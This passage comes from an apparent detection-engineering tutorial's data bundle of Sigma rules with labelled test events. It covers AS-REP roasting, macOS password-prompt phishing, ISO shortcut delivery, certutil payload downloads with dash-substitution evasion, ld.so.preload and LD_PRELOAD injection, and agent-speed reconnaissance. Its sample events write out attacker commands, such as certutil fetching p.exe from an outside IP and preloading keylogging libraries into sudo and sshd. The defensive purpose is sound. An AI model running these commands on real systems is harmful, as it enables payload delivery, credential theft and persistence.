`],targets:[`splunk`,`esql@ecs_windows`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "An attacker runs Rubeus asreproast for svc_print with its default RC4 request", "EventID": 4768, "Status": "0x0", "ServiceName": "krbtgt", "TargetUserName": "svc_print", "PreAuthType": "0", "TicketEncryptionType": "0x17", "IpAddress": "::ffff:198.51.100.40"},
  {"_expect": true, "_note": "An attacker roasts the same account and asks for AES256 to dodge RC4 rules", "EventID": 4768, "Status": "0x0", "ServiceName": "krbtgt", "TargetUserName": "svc_print", "PreAuthType": "0", "TicketEncryptionType": "0x12", "IpAddress": "::ffff:198.51.100.40"},
  {"_expect": false, "_note": "A user logs on to a workstation with a password", "EventID": 4768, "Status": "0x0", "ServiceName": "krbtgt", "TargetUserName": "amoss", "PreAuthType": "2", "TicketEncryptionType": "0x12", "IpAddress": "::ffff:192.0.2.51"},
  {"_expect": false, "_note": "An old RC4 client logs on with pre-authentication", "EventID": 4768, "Status": "0x0", "ServiceName": "krbtgt", "TargetUserName": "kiosk01", "PreAuthType": "2", "TicketEncryptionType": "0x17", "IpAddress": "::ffff:192.0.2.70"},
  {"_expect": false, "_note": "The document scanner authenticates as its legacy account", "EventID": 4768, "Status": "0x0", "ServiceName": "krbtgt", "TargetUserName": "svc_scanfeed", "PreAuthType": "0", "TicketEncryptionType": "0x17", "IpAddress": "::ffff:192.0.2.80"},
  {"_expect": true, "_note": "An attacker roasts the scanner account from a workstation", "EventID": 4768, "Status": "0x0", "ServiceName": "krbtgt", "TargetUserName": "svc_scanfeed", "PreAuthType": "0", "TicketEncryptionType": "0x17", "IpAddress": "::ffff:198.51.100.40"}
]
`},{tutorial:!1,exercise:!1,asks:!1,defaulted:!0,fails:[],section:{id:`turning-the-flag-on-first`,text:`Turning the flag on first`},title:`Kerberos pre-authentication turned off for an account`,rule:`title: Kerberos pre-authentication turned off for an account
logsource:
  product: windows
  service: security
detection:
  selection:
    EventID: 4738
    UserAccountControl|contains: '%%2096'
  condition: selection
level: high
`,pipelines:[],filters:[],targets:[`splunk`,`esql@ecs_windows`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "An attacker with GenericWrite turns off pre-authentication on adm_jdoe", "EventID": 4738, "SubjectUserName": "jsmith", "TargetUserName": "adm_jdoe", "UserAccountControl": "%%2096"},
  {"_expect": false, "_note": "The helpdesk resets a password, which leaves UserAccountControl unchanged", "EventID": 4738, "SubjectUserName": "hd_amoss", "TargetUserName": "amoss", "UserAccountControl": "-"}
]
`}],"deeper/macos-password-prompts":[{tutorial:!1,exercise:!0,asks:!0,defaulted:!0,fails:[],section:{id:`common-rule-failures`,text:`Common rule failures`},title:`Password dialog from osascript`,rule:`title: Password dialog from osascript
logsource:
  product: macos
  category: process_creation
detection:
  selection:
    Image|endswith: '/osascript'
    CommandLine|contains|all:
      - 'display dialog'
      - 'password'
  condition: selection
level: high
`,pipelines:[],filters:[],targets:[`splunk`,`esql`,`kusto@sentinel_asim`,`kusto@microsoft_xdr`,`secops@secops_udm`,`log_scale@crowdstrike_falcon`,`sentinel_one_pq`,`loki`,`athena`,`sqlite`],events:`[
  {"_expect": false, "_note": "The stealer's AppleScript arrives on stdin, so this event has no dialog text to match", "Image": "/usr/bin/osascript", "ParentImage": "/bin/zsh", "CommandLine": "osascript", "User": "jdoe"},
  {"_expect": true, "_note": "The same script checks the password it collected", "Image": "/usr/bin/dscl", "ParentImage": "/usr/bin/osascript", "CommandLine": "dscl . authonly jdoe Example-Passw0rd", "User": "jdoe"},
  {"_expect": false, "_note": "The help desk's script tells the user that a password expires soon", "Image": "/usr/bin/osascript", "ParentImage": "/bin/bash", "CommandLine": "osascript -e display dialog \\"Your Contoso password expires in 3 days\\" buttons {\\"OK\\"}", "User": "jdoe"}
]
`},{tutorial:!1,exercise:!1,asks:!1,defaulted:!0,fails:[],section:{id:`matching-the-password-check`,text:`Matching the password check`},title:`Password checked with dscl`,rule:`title: Password checked with dscl
id: 0b7e5c1d-6f42-4a8e-9d35-2c81f0a4e697
logsource:
  product: macos
  category: process_creation
detection:
  selection:
    Image|endswith: '/dscl'
    CommandLine|contains: 'authonly'
  condition: selection
level: high
`,pipelines:[],filters:[`title: Device management checks local passwords
logsource:
  product: macos
  category: process_creation
filter:
  rules:
    - 0b7e5c1d-6f42-4a8e-9d35-2c81f0a4e697 # Password checked with dscl
  selection:
    ParentImage: '/usr/local/jamf/bin/jamf'
    User: 'root'
  condition: not selection
`],targets:[`splunk`,`esql`,`kusto@sentinel_asim`,`kusto@microsoft_xdr`,`secops@secops_udm`,`sentinel_one_pq`,`loki`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "A stealer's AppleScript checks the typed password", "Image": "/usr/bin/dscl", "ParentImage": "/usr/bin/osascript", "CommandLine": "dscl . authonly jdoe Example-Passw0rd", "User": "jdoe"},
  {"_expect": true, "_note": "A shell script uses the other spelling", "Image": "/usr/bin/dscl", "ParentImage": "/bin/zsh", "CommandLine": "dscl . -authonly jdoe Example-Passw0rd", "User": "jdoe"},
  {"_expect": false, "_note": "An inventory script reads the user's record", "Image": "/usr/bin/dscl", "ParentImage": "/bin/bash", "CommandLine": "dscl . -read /Users/jdoe UserShell", "User": "root"},
  {"_expect": false, "_note": "The device management agent checks a password that it is about to sync", "Image": "/usr/bin/dscl", "ParentImage": "/usr/local/jamf/bin/jamf", "CommandLine": "dscl . -authonly jdoe Example-Passw0rd", "User": "root"}
]
`},{tutorial:!1,exercise:!1,asks:!1,defaulted:!0,fails:[],section:{id:`prompts-on-the-command-line`,text:`Prompts on the command line`},title:`osascript asks for hidden input`,rule:`title: osascript asks for hidden input
logsource:
  product: macos
  category: process_creation
detection:
  selection:
    Image|endswith: '/osascript'
    CommandLine|contains|all:
      - 'display dialog'
      - 'hidden answer'
  condition: selection
level: medium
`,pipelines:[],filters:[],targets:[`splunk`,`esql`,`kusto@sentinel_asim`,`kusto@microsoft_xdr`,`secops@secops_udm`,`log_scale@crowdstrike_falcon`,`sentinel_one_pq`,`loki`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "The Atomic Red Team prompt", "Image": "/usr/bin/osascript", "ParentImage": "/bin/bash", "CommandLine": "osascript -e display dialog \\"To perform a security update MacOS needs your passphrase.\\" with title \\"MacOS Security Update\\" default answer \\"\\" with icon stop with hidden answer", "User": "jdoe"},
  {"_expect": false, "_note": "The help desk's reminder has no input field", "Image": "/usr/bin/osascript", "ParentImage": "/bin/bash", "CommandLine": "osascript -e display dialog \\"Your Contoso password expires in 3 days\\" buttons {\\"OK\\"}", "User": "jdoe"}
]
`}],"deeper/iso-lnk-delivery":[{tutorial:!1,exercise:!0,asks:!0,defaulted:!0,fails:[],section:{id:`common-rule-failures`,text:`Common rule failures`},title:`LOLBin started from a mounted image`,rule:`title: LOLBin started from a mounted image
logsource:
  product: windows
  category: process_creation
detection:
  selection_img:
    Image|endswith:
      - '\\rundll32.exe'
      - '\\regsvr32.exe'
      - '\\cmd.exe'
      - '\\mshta.exe'
      - '\\wscript.exe'
      - '\\cscript.exe'
      - '\\msiexec.exe'
  selection_dir:
    CurrentDirectory|startswith:
      - 'D:\\'
      - 'E:\\'
  condition: all of selection_*
level: high
`,pipelines:[],filters:[],targets:[`splunk`,`esql@ecs_windows`,`kusto@sentinel_asim`,`secops@secops_udm`,`sentinel_one_pq`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "A Bumblebee-style shortcut runs a DLL from the image mounted at E", "ParentImage": "C:\\\\Windows\\\\explorer.exe", "Image": "C:\\\\Windows\\\\System32\\\\rundll32.exe", "CommandLine": "rundll32.exe data\\\\x.dll,IternalJob", "CurrentDirectory": "E:\\\\"},
  {"_expect": true, "_note": "A laptop with an SD card in drive D mounts the image at F and the shortcut runs a batch file", "ParentImage": "C:\\\\Windows\\\\explorer.exe", "Image": "C:\\\\Windows\\\\System32\\\\cmd.exe", "CommandLine": "cmd.exe /c start /min x.bat", "CurrentDirectory": "F:\\\\"},
  {"_expect": true, "_note": "A shortcut runs a VBScript through wscript from an image mounted at G", "ParentImage": "C:\\\\Windows\\\\explorer.exe", "Image": "C:\\\\Windows\\\\System32\\\\wscript.exe", "CommandLine": "wscript.exe //B readme.vbs", "CurrentDirectory": "G:\\\\"},
  {"_expect": false, "_note": "A user opens a command prompt from the Start menu", "ParentImage": "C:\\\\Windows\\\\explorer.exe", "Image": "C:\\\\Windows\\\\System32\\\\cmd.exe", "CommandLine": "\\"C:\\\\Windows\\\\System32\\\\cmd.exe\\"", "CurrentDirectory": "C:\\\\Users\\\\alice\\\\"}
]
`},{tutorial:!1,exercise:!1,asks:!1,defaulted:!0,fails:[],section:{id:`how-to-fix-it`,text:`How to fix it`},title:`LOLBin started from a mounted image`,rule:`title: LOLBin started from a mounted image
id: 6e2b9c41-7d8a-4f35-b1c6-3a9e0f2d5b78
logsource:
  product: windows
  category: process_creation
detection:
  selection_img:
    Image|endswith:
      - '\\rundll32.exe'
      - '\\regsvr32.exe'
      - '\\cmd.exe'
      - '\\mshta.exe'
      - '\\wscript.exe'
      - '\\cscript.exe'
      - '\\msiexec.exe'
  filter_main_system_drive:
    CurrentDirectory|startswith: 'C:\\'
  filter_main_empty:
    CurrentDirectory: ''
  filter_main_null:
    CurrentDirectory: null
  condition: selection_img and not 1 of filter_main_*
level: high
`,pipelines:[],filters:[`title: Contoso application server batch jobs
logsource:
  product: windows
  category: process_creation
filter:
  rules:
    - 6e2b9c41-7d8a-4f35-b1c6-3a9e0f2d5b78 # LOLBin started from a mounted image
  selection:
    Computer|startswith: 'app'
    CurrentDirectory|startswith: 'D:\\Jobs\\'
  condition: not selection
`],targets:[`splunk`,`esql@ecs_windows`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "A Bumblebee-style shortcut runs a DLL from the image mounted at E", "ParentImage": "C:\\\\Windows\\\\explorer.exe", "Image": "C:\\\\Windows\\\\System32\\\\rundll32.exe", "CommandLine": "rundll32.exe data\\\\x.dll,IternalJob", "CurrentDirectory": "E:\\\\", "Computer": "ws042.contoso.com"},
  {"_expect": true, "_note": "A laptop with an SD card in drive D mounts the image at F and the shortcut runs a batch file", "ParentImage": "C:\\\\Windows\\\\explorer.exe", "Image": "C:\\\\Windows\\\\System32\\\\cmd.exe", "CommandLine": "cmd.exe /c start /min x.bat", "CurrentDirectory": "F:\\\\", "Computer": "lt017.contoso.com"},
  {"_expect": true, "_note": "A shortcut runs a VBScript through wscript from an image mounted at G", "ParentImage": "C:\\\\Windows\\\\explorer.exe", "Image": "C:\\\\Windows\\\\System32\\\\wscript.exe", "CommandLine": "wscript.exe //B readme.vbs", "CurrentDirectory": "G:\\\\", "Computer": "ws042.contoso.com"},
  {"_expect": false, "_note": "A user opens a command prompt from the Start menu", "ParentImage": "C:\\\\Windows\\\\explorer.exe", "Image": "C:\\\\Windows\\\\System32\\\\cmd.exe", "CommandLine": "\\"C:\\\\Windows\\\\System32\\\\cmd.exe\\"", "CurrentDirectory": "C:\\\\Users\\\\alice\\\\", "Computer": "ws042.contoso.com"},
  {"_expect": false, "_note": "The nightly export job on an application server runs from its data drive", "ParentImage": "C:\\\\Windows\\\\System32\\\\svchost.exe", "Image": "C:\\\\Windows\\\\System32\\\\cmd.exe", "CommandLine": "cmd.exe /c export.bat", "CurrentDirectory": "D:\\\\Jobs\\\\Export\\\\", "Computer": "app01.contoso.com"},
  {"_expect": true, "_note": "An image mounted at D on a workstation runs its payload", "ParentImage": "C:\\\\Windows\\\\explorer.exe", "Image": "C:\\\\Windows\\\\System32\\\\rundll32.exe", "CommandLine": "rundll32.exe x.dll,Start", "CurrentDirectory": "D:\\\\", "Computer": "ws042.contoso.com"}
]
`},{tutorial:!1,exercise:!1,asks:!1,defaulted:!0,fails:[],section:{id:`red-team-variations`,text:`Red team variations`},title:`Disk image opened by a user`,rule:`title: Disk image opened by a user
logsource:
  product: windows
  category: file_event
detection:
  selection:
    TargetFilename|contains: '\\Microsoft\\Windows\\Recent\\'
    TargetFilename|endswith:
      - '.iso.lnk'
      - '.img.lnk'
      - '.vhd.lnk'
      - '.vhdx.lnk'
  condition: selection
level: medium
`,pipelines:[],filters:[],targets:[`splunk`,`esql@ecs_windows`,`kusto@sentinel_asim`,`kusto@microsoft_xdr`,`secops@secops_udm`,`log_scale@crowdstrike_falcon`,`sentinel_one_pq`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "A user opens an ISO attachment saved from Outlook", "Image": "C:\\\\Windows\\\\explorer.exe", "TargetFilename": "C:\\\\Users\\\\alice\\\\AppData\\\\Roaming\\\\Microsoft\\\\Windows\\\\Recent\\\\invoice_0412.iso.lnk"},
  {"_expect": true, "_note": "A user opens a VHDX downloaded from a file-sharing link", "Image": "C:\\\\Windows\\\\explorer.exe", "TargetFilename": "C:\\\\Users\\\\alice\\\\AppData\\\\Roaming\\\\Microsoft\\\\Windows\\\\Recent\\\\scan.vhdx.lnk"},
  {"_expect": false, "_note": "A user opens a PDF", "Image": "C:\\\\Windows\\\\explorer.exe", "TargetFilename": "C:\\\\Users\\\\alice\\\\AppData\\\\Roaming\\\\Microsoft\\\\Windows\\\\Recent\\\\report.pdf.lnk"}
]
`}],"deeper/windash":[{tutorial:!1,exercise:!0,asks:!0,defaulted:!0,fails:[],section:{id:`switches-with-many-spellings`,text:`Switches with many spellings`},title:`Certutil downloads a file`,rule:`title: Certutil downloads a file
logsource:
  product: windows
  category: process_creation
detection:
  selection_img:
    - Image|endswith: '\\certutil.exe'
    - OriginalFileName: 'CertUtil.exe'
  selection_cli:
    CommandLine|contains:
      - '-urlcache'
      - '-verifyctl'
  selection_url:
    CommandLine|contains: 'http'
  condition: all of selection_*
level: high
`,pipelines:[],filters:[],targets:[`splunk`,`esql@ecs_windows`,`kusto@microsoft_xdr`,`secops@secops_udm`,`log_scale@crowdstrike_falcon`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "An attacker uses certutil with hyphen switches to download a payload", "Image": "C:\\\\Windows\\\\System32\\\\certutil.exe", "CommandLine": "certutil.exe -urlcache -split -f http://203.0.113.7/p.exe C:\\\\Users\\\\Public\\\\p.exe"},
  {"_expect": true, "_note": "An attacker uses certutil with slash switches to download a payload", "Image": "C:\\\\Windows\\\\System32\\\\certutil.exe", "CommandLine": "certutil.exe /urlcache /split /f http://203.0.113.7/p.exe C:\\\\Users\\\\Public\\\\p.exe"},
  {"_expect": true, "_note": "An attacker swaps certutil hyphens for en dash characters to dodge matching", "Image": "C:\\\\Windows\\\\System32\\\\certutil.exe", "CommandLine": "certutil.exe –urlcache –split –f http://203.0.113.7/p.exe C:\\\\Users\\\\Public\\\\p.exe"},
  {"_expect": true, "_note": "An attacker prefixes certutil switches with horizontal bar characters to dodge matching", "Image": "C:\\\\Windows\\\\System32\\\\certutil.exe", "CommandLine": "certutil.exe ―verifyctl ―f http://203.0.113.7/p.exe"},
  {"_expect": false, "_note": "A user dumps a downloaded root certificate with certutil", "Image": "C:\\\\Windows\\\\System32\\\\certutil.exe", "CommandLine": "certutil.exe -dump C:\\\\Users\\\\alice\\\\Downloads\\\\root.cer"}
]
`},{tutorial:!1,exercise:!1,asks:!1,defaulted:!0,fails:[],section:{id:`the-windash-fix`,text:`The windash fix`},title:`Certutil downloads a file`,rule:`title: Certutil downloads a file
id: 4b8f2d71-5c3e-4a6b-9e0d-7f1a2b3c4d5e
logsource:
  product: windows
  category: process_creation
detection:
  selection_img:
    - Image|endswith: '\\certutil.exe'
    - OriginalFileName: 'CertUtil.exe'
  selection_cli:
    CommandLine|windash|contains:
      - '-urlcache'
      - '-verifyctl'
  selection_url:
    CommandLine|contains: 'http'
  condition: all of selection_*
level: high
`,pipelines:[],filters:[`title: Contoso deployment agent downloads
logsource:
  product: windows
  category: process_creation
filter:
  rules:
    - 4b8f2d71-5c3e-4a6b-9e0d-7f1a2b3c4d5e # Certutil downloads a file
  selection:
    ParentImage: 'C:\\Program Files\\Contoso\\Deploy\\deploy-agent.exe'
  condition: not selection
`],targets:[`splunk`,`esql@ecs_windows`,`kusto@microsoft_xdr`,`secops@secops_udm`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "An attacker uses certutil with hyphen switches to download a payload", "Image": "C:\\\\Windows\\\\System32\\\\certutil.exe", "ParentImage": "C:\\\\Windows\\\\System32\\\\cmd.exe", "CommandLine": "certutil.exe -urlcache -split -f http://203.0.113.7/p.exe C:\\\\Users\\\\Public\\\\p.exe"},
  {"_expect": true, "_note": "An attacker uses certutil with slash switches to download a payload", "Image": "C:\\\\Windows\\\\System32\\\\certutil.exe", "ParentImage": "C:\\\\Windows\\\\System32\\\\cmd.exe", "CommandLine": "certutil.exe /urlcache /split /f http://203.0.113.7/p.exe C:\\\\Users\\\\Public\\\\p.exe"},
  {"_expect": true, "_note": "An attacker swaps certutil hyphens for en dash characters to dodge matching", "Image": "C:\\\\Windows\\\\System32\\\\certutil.exe", "ParentImage": "C:\\\\Windows\\\\System32\\\\cmd.exe", "CommandLine": "certutil.exe –urlcache –split –f http://203.0.113.7/p.exe C:\\\\Users\\\\Public\\\\p.exe"},
  {"_expect": true, "_note": "An attacker prefixes certutil switches with horizontal bar characters to dodge matching", "Image": "C:\\\\Windows\\\\System32\\\\certutil.exe", "ParentImage": "C:\\\\Windows\\\\System32\\\\cmd.exe", "CommandLine": "certutil.exe ―verifyctl ―f http://203.0.113.7/p.exe"},
  {"_expect": false, "_note": "A user dumps a downloaded root certificate with certutil", "Image": "C:\\\\Windows\\\\System32\\\\certutil.exe", "ParentImage": "C:\\\\Windows\\\\explorer.exe", "CommandLine": "certutil.exe -dump C:\\\\Users\\\\alice\\\\Downloads\\\\root.cer"},
  {"_expect": false, "_note": "The Contoso deploy agent downloads its update package with certutil from an internal host", "Image": "C:\\\\Windows\\\\System32\\\\certutil.exe", "ParentImage": "C:\\\\Program Files\\\\Contoso\\\\Deploy\\\\deploy-agent.exe", "CommandLine": "certutil.exe -urlcache -f http://deploy.contoso.com/pkg/agent-update.msi C:\\\\ProgramData\\\\Contoso\\\\agent-update.msi"},
  {"_expect": true, "_note": "An attacker appends the internal deploy host to a malicious URL as a decoy", "Image": "C:\\\\Windows\\\\System32\\\\certutil.exe", "ParentImage": "C:\\\\Windows\\\\System32\\\\cmd.exe", "CommandLine": "certutil.exe /urlcache /f http://203.0.113.7/p.exe?deploy.contoso.com C:\\\\Users\\\\Public\\\\p.exe"}
]
`}],"deeper/ld-preload":[{tutorial:!1,exercise:!0,asks:!0,defaulted:!0,fails:[],section:{id:`matching-the-path-record`,text:`Matching the PATH record`},title:`Modification of ld.so.preload`,rule:`title: Modification of ld.so.preload
logsource:
  product: linux
  service: auditd
detection:
  selection:
    type: 'PATH'
    name: '/etc/ld.so.preload'
  condition: selection
level: high
`,pipelines:[],filters:[],targets:[`splunk`,`esql`,`loki`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "echo /lib/x86_64-linux-gnu/libsystem.so > /etc/ld.so.preload", "type": "PATH", "name": "/etc/ld.so.preload", "nametype": "CREATE", "host": "web01.contoso.com"},
  {"_expect": true, "_note": "cd /etc && echo /usr/lib/libntp.so > ld.so.preload", "type": "PATH", "name": "ld.so.preload", "nametype": "CREATE", "host": "web01.contoso.com"},
  {"_expect": true, "_note": "The installer writes through a relative path from /tmp", "type": "PATH", "name": "../etc/ld.so.preload", "nametype": "NORMAL", "host": "web01.contoso.com"},
  {"_expect": false, "_note": "An administrator adds a library directory to ld.so.conf.d", "type": "PATH", "name": "/etc/ld.so.conf.d/contoso.conf", "nametype": "CREATE", "host": "web01.contoso.com"}
]
`},{tutorial:!1,exercise:!1,asks:!1,defaulted:!0,fails:[],section:{id:`the-fixed-auditd-rule`,text:`The fixed auditd rule`},title:`ld.so.preload written`,rule:`title: ld.so.preload written
id: 6d2f8b41-3c7a-4e95-b1d6-8a0e4c2f7b39
logsource:
  product: linux
  service: auditd
detection:
  selection_key:
    type: 'SYSCALL'
    key:
      - 'ld_preload'
      - 'systemwide_preloads'
  selection_path:
    type: 'PATH'
    name|endswith: 'ld.so.preload'
  condition: 1 of selection_*
level: high
`,pipelines:[],filters:[`title: Contoso APM agent preloads its library
logsource:
  product: linux
  service: auditd
filter:
  rules:
    - 6d2f8b41-3c7a-4e95-b1d6-8a0e4c2f7b39 # ld.so.preload written
  selection:
    exe: '/opt/contoso-apm/bin/apm-install'
    auid: '4294967295'
  condition: not selection
`],targets:[`splunk`,`esql`,`loki`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "echo /lib/x86_64-linux-gnu/libsystem.so > /etc/ld.so.preload", "type": "PATH", "name": "/etc/ld.so.preload", "nametype": "CREATE", "host": "web01.contoso.com"},
  {"_expect": true, "_note": "cd /etc && echo /usr/lib/libntp.so > ld.so.preload", "type": "PATH", "name": "ld.so.preload", "nametype": "CREATE", "host": "web01.contoso.com"},
  {"_expect": true, "_note": "The installer writes through a relative path from /tmp", "type": "PATH", "name": "../etc/ld.so.preload", "nametype": "NORMAL", "host": "web01.contoso.com"},
  {"_expect": true, "_note": "The SYSCALL record for the same write, tagged by the watch", "type": "SYSCALL", "key": "ld_preload", "syscall": "openat", "exe": "/usr/bin/bash", "auid": "1003", "host": "web01.contoso.com"},
  {"_expect": false, "_note": "An administrator adds a library directory to ld.so.conf.d", "type": "PATH", "name": "/etc/ld.so.conf.d/contoso.conf", "nametype": "CREATE", "host": "web01.contoso.com"},
  {"_expect": false, "_note": "The Contoso APM agent installer registers its library", "type": "SYSCALL", "key": "ld_preload", "syscall": "openat", "exe": "/opt/contoso-apm/bin/apm-install", "auid": "4294967295", "host": "app03.contoso.com"}
]
`},{tutorial:!1,exercise:!1,asks:!1,defaulted:!0,fails:[],section:{id:`ld_preload-on-the-command-line`,text:`LD_PRELOAD on the command line`},title:`LD_PRELOAD set on a command line`,rule:`title: LD_PRELOAD set on a command line
logsource:
  product: linux
  category: process_creation
detection:
  selection_img:
    Image|endswith:
      - '/bash'
      - '/dash'
      - '/sh'
      - '/zsh'
      - '/env'
      - '/sudo'
  selection_preload:
    CommandLine|contains: 'LD_PRELOAD='
  filter_optional_build:
    ParentImage|endswith:
      - '/make'
      - '/ninja'
  condition: all of selection_* and not 1 of filter_optional_*
level: medium
`,pipelines:[],filters:[],targets:[`splunk`,`esql`,`kusto@sentinel_asim`,`kusto@microsoft_xdr`,`secops@secops_udm`,`log_scale@crowdstrike_falcon`,`sentinel_one_pq`,`loki`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "A deploy user whose sudoers keeps LD_PRELOAD loads a library into root find", "Image": "/usr/bin/sudo", "ParentImage": "/usr/bin/bash", "CommandLine": "sudo LD_PRELOAD=/dev/shm/.x.so /usr/bin/find", "User": "deploy"},
  {"_expect": true, "_note": "A web exploit preloads a keylogging library into its own process", "Image": "/usr/bin/sh", "ParentImage": "/usr/sbin/apache2", "CommandLine": "sh -c LD_PRELOAD=/dev/shm/.x.so /tmp/.cache/agent", "User": "www-data"},
  {"_expect": true, "_note": "An attacker uses env to preload into sshd for a test login", "Image": "/usr/bin/env", "ParentImage": "/usr/bin/bash", "CommandLine": "env LD_PRELOAD=/var/tmp/libkeys.so /usr/sbin/sshd -p 2222", "User": "root"},
  {"_expect": false, "_note": "A build runs its tests with a sanitizer library", "Image": "/usr/bin/sh", "ParentImage": "/usr/bin/make", "CommandLine": "sh -c LD_PRELOAD=/usr/lib/x86_64-linux-gnu/libasan.so.8 ./run-tests", "User": "builder"}
]
`}],"deeper/machine-speed":[{tutorial:!1,exercise:!0,asks:!0,defaulted:!0,fails:[],section:{id:`common-rule-failures`,text:`Common rule failures`},title:`Interactive recon command`,rule:`title: Interactive recon command
id: 6f2c8a41-3b7d-4e19-9a5c-2d8e0f4b7c13
name: interactive_recon_command
logsource:
  product: linux
  category: process_creation
detection:
  selection:
    Image|endswith:
      - '/whoami'
      - '/id'
      - '/uname'
      - '/hostname'
      - '/ps'
      - '/ss'
      - '/netstat'
      - '/ip'
      - '/env'
      - '/find'
      - '/docker'
      - '/psql'
  condition: selection
level: informational
---
title: Many recon commands on one host
correlation:
  type: event_count
  rules:
    - interactive_recon_command
  group-by:
    - Computer
  timespan: 1h
  condition:
    gte: 20
level: high
`,pipelines:[],filters:[],targets:[`splunk`,`esql`,`log_scale@crowdstrike_falcon`,`loki`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "agent", "Computer": "bastion.contoso.com", "User": "ubuntu", "LogonId": "4217", "Image": "/usr/bin/whoami", "CommandLine": "whoami", "ParentImage": "/usr/bin/bash", "ParentCommandLine": "bash"},
  {"_expect": true, "_note": "agent", "Computer": "bastion.contoso.com", "User": "ubuntu", "LogonId": "4217", "Image": "/usr/bin/docker", "CommandLine": "docker ps -a", "ParentImage": "/usr/bin/bash", "ParentCommandLine": "bash"},
  {"_expect": true, "_note": "agent", "Computer": "bastion.contoso.com", "User": "ubuntu", "LogonId": "4217", "Image": "/usr/bin/psql", "CommandLine": "psql -h db.contoso.com -U app -c \\\\dt", "ParentImage": "/usr/bin/bash", "ParentCommandLine": "bash"},
  {"_expect": true, "_note": "human admin, the threshold decides", "Computer": "bastion.contoso.com", "User": "alice", "LogonId": "3980", "Image": "/usr/bin/ps", "CommandLine": "ps aux", "ParentImage": "/usr/bin/bash", "ParentCommandLine": "-bash"},
  {"_expect": true, "_note": "ansible account at a shell", "Computer": "bastion.contoso.com", "User": "ansible", "LogonId": "4402", "Image": "/usr/bin/id", "CommandLine": "id", "ParentImage": "/usr/bin/bash", "ParentCommandLine": "-bash"},
  {"_expect": false, "_note": "Ansible fact gathering", "Computer": "bastion.contoso.com", "User": "ansible", "LogonId": "4399", "Image": "/usr/bin/uname", "CommandLine": "uname -a", "ParentImage": "/usr/bin/python3", "ParentCommandLine": "/usr/bin/python3 /home/ansible/.ansible/tmp/ansible-tmp-1/AnsiballZ_setup.py"},
  {"_expect": false, "_note": "CI job", "Computer": "bastion.contoso.com", "User": "gitlab-runner", "LogonId": "4294967295", "Image": "/usr/bin/docker", "CommandLine": "docker ps", "ParentImage": "/usr/bin/gitlab-runner", "ParentCommandLine": "/usr/bin/gitlab-runner run"},
  {"_expect": false, "_note": "monitoring check", "Computer": "bastion.contoso.com", "User": "zabbix", "LogonId": "4294967295", "Image": "/usr/bin/ss", "CommandLine": "ss -tln", "ParentImage": "/usr/sbin/zabbix_agentd", "ParentCommandLine": "/usr/sbin/zabbix_agentd -c /etc/zabbix/zabbix_agentd.conf"}
]
`,replay:`[
  {"note": "An agent runs eight commands in 21 seconds", "alert": true, "every": "3s", "events": [
    {"Computer": "bastion.contoso.com", "User": "ubuntu", "LogonId": "4217", "Image": "/usr/bin/whoami", "ParentImage": "/usr/bin/bash"},
    {"Computer": "bastion.contoso.com", "User": "ubuntu", "LogonId": "4217", "Image": "/usr/bin/id", "ParentImage": "/usr/bin/bash"},
    {"Computer": "bastion.contoso.com", "User": "ubuntu", "LogonId": "4217", "Image": "/usr/bin/uname", "ParentImage": "/usr/bin/bash"},
    {"Computer": "bastion.contoso.com", "User": "ubuntu", "LogonId": "4217", "Image": "/usr/bin/hostname", "ParentImage": "/usr/bin/bash"},
    {"Computer": "bastion.contoso.com", "User": "ubuntu", "LogonId": "4217", "Image": "/usr/bin/ps", "ParentImage": "/usr/bin/bash"},
    {"Computer": "bastion.contoso.com", "User": "ubuntu", "LogonId": "4217", "Image": "/usr/bin/ss", "ParentImage": "/usr/bin/bash"},
    {"Computer": "bastion.contoso.com", "User": "ubuntu", "LogonId": "4217", "Image": "/usr/bin/docker", "ParentImage": "/usr/bin/bash"},
    {"Computer": "bastion.contoso.com", "User": "ubuntu", "LogonId": "4217", "Image": "/usr/bin/psql", "ParentImage": "/usr/bin/bash"}
  ]},
  {"note": "Three admins run nine commands each over 52 minutes", "alert": false, "every": "2m", "events": [
    {"_times": 9, "Computer": "bastion.contoso.com", "User": "alice", "LogonId": "3980", "Image": "/usr/bin/ps", "ParentImage": "/usr/bin/bash"},
    {"_times": 9, "Computer": "bastion.contoso.com", "User": "mpatel", "LogonId": "4011", "Image": "/usr/bin/ss", "ParentImage": "/usr/bin/bash"},
    {"_times": 9, "Computer": "bastion.contoso.com", "User": "jlee", "LogonId": "4102", "Image": "/usr/bin/find", "ParentImage": "/usr/bin/bash"}
  ]}
]
`},{tutorial:!1,exercise:!1,asks:!1,defaulted:!0,fails:[],section:{id:`count-per-session`,text:`Count per session`},title:`Interactive recon command`,rule:`title: Interactive recon command
id: 6f2c8a41-3b7d-4e19-9a5c-2d8e0f4b7c13
name: interactive_recon_command
logsource:
  product: linux
  category: process_creation
detection:
  selection:
    Image|endswith:
      - '/whoami'
      - '/id'
      - '/uname'
      - '/hostname'
      - '/ps'
      - '/ss'
      - '/netstat'
      - '/ip'
      - '/env'
      - '/find'
      - '/docker'
      - '/psql'
  condition: selection
level: informational
---
title: Machine-speed shell session
correlation:
  type: event_count
  rules:
    - interactive_recon_command
  group-by:
    - Computer
    - User
    - LogonId
  timespan: 30s
  condition:
    gte: 8
level: high
`,pipelines:[],filters:[`title: Automation that runs recon commands
logsource:
  product: linux
  category: process_creation
filter:
  rules:
    - 6f2c8a41-3b7d-4e19-9a5c-2d8e0f4b7c13 # Interactive recon command
  ansible:
    User: 'ansible'
    ParentCommandLine|contains: '/AnsiballZ_'
  ci_runner:
    User: 'gitlab-runner'
    ParentImage|endswith: '/gitlab-runner'
  monitoring:
    User: 'zabbix'
    ParentImage|endswith: '/zabbix_agentd'
  condition: not (ansible or ci_runner or monitoring)
`],targets:[`splunk`,`esql`,`log_scale@crowdstrike_falcon`,`loki`,`athena`,`sqlite`],events:`[
